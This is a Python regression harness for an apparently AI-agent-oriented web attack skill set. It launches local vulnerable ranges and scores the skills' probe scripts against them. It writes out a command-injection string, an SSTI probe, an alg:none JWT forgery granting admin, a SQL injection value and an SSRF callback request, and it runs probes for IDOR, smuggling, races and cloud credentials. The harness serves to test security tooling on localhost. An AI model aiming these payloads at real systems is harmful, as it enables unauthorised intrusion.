#!/usr/bin/env python3
"""
harness.py [--base-port 18087]

ARTEX 攻击技能族自证靶场回归：起 range + callback server，用技能自带检测脚本打靶，
输出 PASS/FAIL 记分卡。stdlib only。用法：python tools/selftest/harness.py
覆盖：技能 lint、SQLi 探测、IDOR 双账号、竞态 last-byte、上传矩阵解析、目录爆破、
SSRF 回连、payload 生成器、靶场语义自检（命令注入/SSTI/JWT alg:none）。
"""
import base64, hashlib, json, os, re, socket, subprocess, sys, time, urllib.parse, urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(os.path.dirname(HERE))
SKILLS = os.path.join(ROOT, "skills")
PORT = 18087
CB_PORT = 18088
SMG_PORT = 18090
SMG = "http://127.0.0.1:" + str(SMG_PORT)
WS_PORT = 18093
WS = "ws://127.0.0.1:" + str(WS_PORT)
BASE = "http://127.0.0.1:" + str(PORT)
PY = sys.executable

RESULTS = []

def record(name, ok, detail=""):
    RESULTS.append((name, bool(ok), detail))
    print(("PASS " if ok else "FAIL ") + name + ("  - " + detail if detail else ""))

# ---------- 1. skill lint ----------
FAMILY = ["attack-playbook", "injection-exploit", "ssrf-exploit", "authz-bypass",
          "file-upload-exploit", "xss-exploit", "brute-force", "component-exploit",
          "deserialization-exploit", "race-condition", "cache-poisoning",
          "graphql-exploit", "logic-abuse", "chain-attack", "misconfig-exploit",
          "request-smuggling", "oauth-flow-abuse", "nosql-injection",
          "prototype-pollution", "password-reset-poisoning", "cache-deception",
          "websocket-abuse", "container-exploit", "cloud-cred-abuse"]

def lint_skills():
    bad = []
    for s in FAMILY + ["tool-armory"]:
        p = os.path.join(SKILLS, s, "SKILL.md")
        if not os.path.isfile(p):
            bad.append(s + ":missing"); continue
        md = open(p, encoding="utf-8").read()
        m = re.search(r"^name:\s*(\S+)", md, re.M)
        if not m or m.group(1).strip() != s:
            bad.append(s + ":name-mismatch")
        if not re.search(r"^description:\s*\S", md, re.M):
            bad.append(s + ":no-description")
        if s in FAMILY:
            for section in ("边界与禁止", "完成定义"):
                if ("## " + section) not in md:
                    bad.append(s + ":missing-" + section)
            if s != "attack-playbook" and ("## 与平台工具的契约" not in md):
                bad.append(s + ":missing-contract")
    record("skill-lint(%d)" % (len(FAMILY) + 1), not bad, ",".join(bad) or "all frontmatter+sections ok")

# ---------- helpers ----------
def wait_port(port, timeout=15):
    end = time.time() + timeout
    while time.time() < end:
        try:
            s = socket.create_connection(("127.0.0.1", port), 1); s.close(); return True
        except Exception:
            time.sleep(0.2)
    return False

def http_get(url, headers=None, timeout=10):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")
    except Exception as e:
        return 0, str(e)

def run_script(path, args, timeout=120):
    # Windows 默认 GBK 会把探针的 UTF-8 中文输出炸成 UnicodeDecodeError（reader 线程
    # 崩溃后 stdout 为 None，见 2026-11-03 实测），显式 UTF-8 + 容错替换。
    p = subprocess.run([PY, path] + args, capture_output=True, timeout=timeout, cwd=HERE,
                       encoding="utf-8", errors="replace")
    return p.returncode, (p.stdout or "") + (p.stderr or "")

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

# ---------- 2. range sanity ----------
def range_sanity():
    st, body = http_get(BASE + "/search?q=" + urllib.parse.quote("a; echo marker99;"))
    record("range-cmdi-sim", "marker99" in body, body[:80])
    st, body = http_get(BASE + "/render?tpl=" + urllib.parse.quote("{{7*7}}"))
    record("range-ssti-sim", "49" in body, body[:80])
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    p = b64u(json.dumps({"user": "alice", "role": "admin"}).encode())
    none_token = h + "." + p + "."
    st, body = http_get(BASE + "/api/whoami", {"Authorization": "Bearer " + none_token})
    ok = st == 200 and "alice" in body
    record("range-jwt-none(漏洞语义)", ok, body[:80])
    st, body = http_get(BASE + "/api/order/1001")
    record("range-noauth-denied(基线)", st == 401, str(st))

# ---------- 3. injection_probe ----------
def test_sqli():
    rc, out = run_script(os.path.join(SKILLS, "injection-exploit", "scripts", "injection_probe.py"),
                         ["-u", BASE + "/api/user?id=2", "--params", "id", "--mode", "all", "--rate", "20", "--out", "out-inj"])
    ok = rc == 0 and ("BOOL" in out or "ERROR:sqlite" in out)
    lines = [l for l in out.strip().splitlines() if l.strip()]
    record("injection_probe(SQLi 判别)", ok, lines[-2] if len(lines) >= 2 else "no output")

# ---------- 4. idor_diff ----------
def test_idor():
    tok = {}
    for u in ("alice", "bob"):
        data = urllib.parse.urlencode({"user": u, "pass": "password123"}).encode()
        req = urllib.request.Request(BASE + "/login", data=data)
        with urllib.request.urlopen(req, timeout=10) as r:
            tok[u] = json.loads(r.read()).get("token", "")
    rc, out = run_script(os.path.join(SKILLS, "authz-bypass", "scripts", "idor_diff.py"),
                         ["--acc-a", "Cookie: token=" + tok["alice"], "--acc-b", "Cookie: token=" + tok["bob"],
                          "--url", BASE + "/api/order/{id}", "--ids", "1001,1002", "--field", "owner",
                          "--rate", "20", "--out", "out-idor"])
    matrix = {}
    try: matrix = json.load(open("out-idor/matrix.json", encoding="utf-8"))
    except Exception: pass
    hits = sum(1 for x in matrix.get("matrix", []) if x.get("verdict") == "IDOR-HIT")
    record("idor_diff(双账号越权)", rc == 0 and hits >= 1, "hits=" + str(hits))

# ---------- 5. race_probe ----------
def test_race():
    req = ("POST /redeem HTTP/1.1\r\nHost: 127.0.0.1:" + str(PORT) + "\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n"
           "Connection: close\r\n\r\ncode=RANGE-CODE").encode()
    open("race-req.txt", "wb").write(req)
    rc, out = run_script(os.path.join(SKILLS, "race-condition", "scripts", "race_probe.py"),
                         ["-u", BASE + "/redeem", "--req-file", "race-req.txt", "--mode", "lastbyte",
                          "--concurrency", "15", "--rounds", "2", "--success-re", "redeemed", "--out", "out-race"])
    rep = {}
    try: rep = json.load(open("out-race/report.json", encoding="utf-8"))
    except Exception: pass
    hits = sum(len(r.get("hits", [])) for r in rep.get("rounds", []))
    record("race_probe(竞态命中>=2)", hits >= 2, "hits=" + str(hits) + " stopped=" + str(rep.get("stopped", "?")))

# ---------- 6. upload_matrix ----------
def test_upload():
    rc, out = run_script(os.path.join(SKILLS, "file-upload-exploit", "scripts", "upload_matrix.py"),
                         ["-u", BASE + "/upload", "-f", "file", "--check", BASE + "/up/{NAME}",
                          "--rate", "20", "--out", "out-up"])
    rep = {}
    try: rep = json.load(open("out-up/report.json", encoding="utf-8"))
    except Exception: pass
    parsed = [x["name"] for x in rep.get("results", []) if x.get("parsed")]
    record("upload_matrix(解析判定)", rc == 0 and len(parsed) >= 1, "parsed=" + (",".join(parsed) or "none"))

# ---------- 7. brute path ----------
def test_brute():
    wl = ["about", "contact", "hidden-admin-portal", "team"]
    open("wl.txt", "w").write("\n".join(wl))
    rc, out = run_script(os.path.join(SKILLS, "brute-force", "scripts", "brute.py"),
                         ["path", "-u", BASE, "--wordlist", "wl.txt", "--rate", "50", "--out", "out-brute"])
    record("brute_path(目录发现)", rc == 0 and "FOUND /hidden-admin-portal" in out, out.strip().splitlines()[-1] if out.strip() else "no output")

# ---------- 8. ssrf -> callback ----------
def test_ssrf():
    token = "range-ssrf-" + str(int(time.time()))
    st, body = http_get(BASE + "/ping?url=" + urllib.parse.quote("http://127.0.0.1:" + str(CB_PORT) + "/" + token))
    time.sleep(0.5)
    logf = os.path.join(HERE, "cb.jsonl")
    logged = os.path.isfile(logf) and token in open(logf, encoding="utf-8").read()
    record("ssrf(callback 回连闭环)", logged, (body[:100] or str(st)))

# ---------- 9. xss_payloads ----------
def test_xssgen():
    rc, out = run_script(os.path.join(SKILLS, "xss-exploit", "scripts", "xss_payloads.py"),
                         ["--context", "html", "--filtered", "<>", "--out", "out-xss"])
    ok = rc == 0 and "probe viable:" in out
    record("xss_payloads(生成器)", ok, out.strip().splitlines()[0] if out.strip() else "no output")

# ---------- 10. oauth_flow ----------
def test_oauth():
    rc, out = run_script(os.path.join(SKILLS, "oauth-flow-abuse", "scripts", "oauth_probe.py"),
                         ["-u", BASE, "--out", "out-oauth"])
    rep = {}
    try: rep = json.load(open("out-oauth/report.json", encoding="utf-8"))
    except Exception: pass
    record("oauth_probe(流程缺陷>=3)", rep.get("hits", 0) >= 3, "hits=" + str(rep.get("hits", 0)))

# ---------- 11. nosql ----------
def test_nosql():
    rc, out = run_script(os.path.join(SKILLS, "nosql-injection", "scripts", "nosql_probe.py"),
                         ["-u", BASE, "--out", "out-nosql"])
    rep = {}
    try: rep = json.load(open("out-nosql/report.json", encoding="utf-8"))
    except Exception: pass
    record("nosql_probe(操作符注入)", rep.get("hits", 0) >= 3, "hits=" + str(rep.get("hits", 0)))

# ---------- 12. pollution ----------
def test_pollution():
    rc, out = run_script(os.path.join(SKILLS, "prototype-pollution", "scripts", "pollution_probe.py"),
                         ["-u", BASE, "--out", "out-pp"])
    rep = {}
    try: rep = json.load(open("out-pp/report.json", encoding="utf-8"))
    except Exception: pass
    record("pollution_probe(原型污染)", rep.get("hits", 0) >= 3, "hits=" + str(rep.get("hits", 0)))

# ---------- 13. reset poisoning ----------
def test_reset():
    rc, out = run_script(os.path.join(SKILLS, "password-reset-poisoning", "scripts", "reset_probe.py"),
                         ["-u", BASE, "--out", "out-reset"])
    rep = {}
    try: rep = json.load(open("out-reset/report.json", encoding="utf-8"))
    except Exception: pass
    record("reset_probe(重置投毒)", rep.get("hits", 0) >= 3, "hits=" + str(rep.get("hits", 0)))

# ---------- 14. cache deception ----------
def test_deception():
    rc, out = run_script(os.path.join(SKILLS, "cache-deception", "scripts", "deception_probe.py"),
                         ["-u", BASE, "--out", "out-decep"])
    rep = {}
    try: rep = json.load(open("out-decep/report.json", encoding="utf-8"))
    except Exception: pass
    record("deception_probe(缓存欺骗)", rep.get("hits", 0) >= 3, "hits=" + str(rep.get("hits", 0)))

# ---------- 15. second-order injection (inline) ----------
def test_second_order():
    # 存储：正常用户 + 带注入的昵称（存储位无过滤）
    data = urllib.parse.urlencode({"user": "alice", "nick": "x' OR '1'='1"}).encode()
    req = urllib.request.Request(BASE + "/profile", data=data)
    with urllib.request.urlopen(req, timeout=10) as r:
        json.loads(r.read())
    # 触发：另一上下文（admin 视图）把存储值拼进 SQL
    st, body = http_get(BASE + "/admin/view?user=alice")
    ok = st == 200 and '"rows"' in body and len(json.loads(body or "{}").get("rows", [])) >= 1
    record("second_order(存储值进第二 SQL 上下文)", ok, (body or str(st))[:80])

# ---------- 16. websocket abuse ----------
def test_websocket():
    rc, out = run_script(os.path.join(SKILLS, "websocket-abuse", "scripts", "ws_probe.py"),
                         ["-u", WS, "--out", "out-ws"])
    rep = {}
    try: rep = json.load(open("out-ws/report.json", encoding="utf-8"))
    except Exception: pass
    findings = rep.get("findings", [])
    hits = rep.get("hits", 0)
    # 要求：CSWSH + 消息层越权命中，且两条安全端基线也成立（判别非恒真）。
    base_ok = sum(1 for f in findings if f.get("check", "").startswith("基线") and f.get("verdict") == "HIT") >= 2
    record("ws_probe(CSWSH+消息层越权)", hits >= 4 and base_ok, "hits=%d baselines=%s" % (hits, base_ok))


# ---------- 17. smuggling ----------
def test_smuggling():
    rc, out = run_script(os.path.join(SKILLS, "request-smuggling", "scripts", "smuggle_probe.py"),
                         ["-u", SMG, "--out", "out-smg"])
    rep = {}
    try: rep = json.load(open("out-smg/report.json", encoding="utf-8"))
    except Exception: pass
    record("smuggle_probe(CL.TE desync)", rep.get("hits", 0) >= 2, "hits=" + str(rep.get("hits", 0)))

# ---------- 18. container exposure ----------
def test_container():
    rc, out = run_script(os.path.join(SKILLS, "container-exploit", "scripts", "container_probe.py"),
                         ["-u", BASE, "--out", "out-container"])
    rep = {}
    try: rep = json.load(open("out-container/report.json", encoding="utf-8"))
    except Exception: pass
    findings = rep.get("findings", [])
    hits = rep.get("hits", 0)
    auth_rows = [f for f in findings if f.get("verdict") == "AUTH"]
    # 命中 ≥4 且至少 1 条 AUTH（secrets 403 基线）→ 判别非恒真（有权限边界）。
    record("container_probe(编排面只读命中)", rc == 0 and hits >= 4 and len(auth_rows) >= 1,
           "hits=%d auth=%d" % (hits, len(auth_rows)))

# ---------- 19. cloud credential boundary ----------
def test_cloud_cred():
    rc, out = run_script(os.path.join(SKILLS, "cloud-cred-abuse", "scripts", "cred_probe.py"),
                         ["--endpoint", BASE + "/cloud-cred", "--token", "mock-cred-token-12345678",
                          "--out", "out-cred"])
    rep = {}
    try: rep = json.load(open("out-cred/report.json", encoding="utf-8"))
    except Exception: pass
    findings = rep.get("findings", [])
    hits = rep.get("hits", 0)
    auth_rows = [f for f in findings if f.get("verdict") == "AUTH"]
    # 命中 ≥3（存在性+身份+至少一个边界）且明文 token 未落入报告（脱敏纪律）。
    leaked = any("mock-cred-token-12345678" in json.dumps(f, ensure_ascii=False) for f in findings)
    record("cred_probe(云凭据边界)", rc == 0 and hits >= 3 and not leaked,
           "hits=%d auth=%d leaked_token=%s" % (hits, len(auth_rows), leaked))

def main():
    os.chdir(HERE)
    print("== ARTEX 攻击技能族自证靶场 ==")
    lint_skills()
    rng = subprocess.Popen([PY, os.path.join(HERE, "range.py"), "--port", str(PORT), "--updir", "up"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    cb = subprocess.Popen([PY, os.path.join(SKILLS, "ssrf-exploit", "scripts", "callback_server.py"),
                           "--port", str(CB_PORT), "--log", "cb.jsonl"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    smg = subprocess.Popen([PY, os.path.join(HERE, "range_smuggle.py"), "--port", str(SMG_PORT)],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    wsr = subprocess.Popen([PY, os.path.join(HERE, "range_ws.py"), "--port", str(WS_PORT)],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        if not wait_port(PORT):
            record("range-startup", False, "port not open"); return
        if not wait_port(CB_PORT):
            record("callback-startup", False, "port not open"); return
        if not wait_port(SMG_PORT):
            record("smuggle-startup", False, "port not open"); return
        if not wait_port(WS_PORT):
            record("ws-startup", False, "port not open"); return
        record("range-startup", True, "range+callback+smuggle+ws up")
        range_sanity()
        test_sqli()
        test_idor()
        test_race()
        test_upload()
        test_brute()
        test_ssrf()
        test_xssgen()
        test_oauth()
        test_nosql()
        test_pollution()
        test_reset()
        test_deception()
        test_second_order()
        test_smuggling()
        test_websocket()
        test_container()
        test_cloud_cred()
    finally:
        rng.terminate(); cb.terminate(); smg.terminate(); wsr.terminate()
    passed = sum(1 for _, ok, _ in RESULTS if ok)
    print("== scorecard: %d/%d passed ==" % (passed, len(RESULTS)))
    sys.exit(0 if passed == len(RESULTS) else 1)

if __name__ == "__main__":
    main()